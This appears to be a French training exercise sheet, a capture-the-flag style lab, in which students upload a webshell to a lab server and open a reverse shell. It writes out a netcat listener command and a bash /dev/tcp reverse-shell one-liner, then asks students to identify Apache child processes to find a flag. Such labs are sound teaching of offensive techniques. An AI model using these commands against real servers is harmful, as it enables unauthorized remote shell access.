TODO (fichier manquant) : ce challenge utilisait un webshell "yop" fourni par l'ancienne plateforme
(yopwebshell.php), qui n'existe plus. À recréer ou remplacer avant d'ouvrir ce challenge aux étudiants.

Uploadez et Executez votre webshell.

Lisez les premières lignes du shell... Pas de bol, netcat n'est pas installé sur le serveur. Il va falloir utiliser bash ou python.

Mettez un netcat en écoute sur votre kali en remplaçant 4444 par un port libre entre 6000 et 8000.
````
nc -lvp 4444
````
Utilisez un reverse shell en bash via la commande shell du webshell, par exemple :
````
bash -c 'bash -i >& /dev/tcp/VOTRE_IP/4444 0>&1'
````

L'option f de ps affiche les process et leurs fils. 
````
ps xf
````
Identifiez le nombre de process lancés par apache pour servir les requêtes. 
Les process disponibles sont ceux sans fils.
Votre process est identifiable par le port sur la ligne 
````
\_  XX -c bash -i >& /dev/tcp/10.71.0.3/MON_PORT 0>&1
````
Il est bloqué.

Le flag est le nom du shell caché par XX.
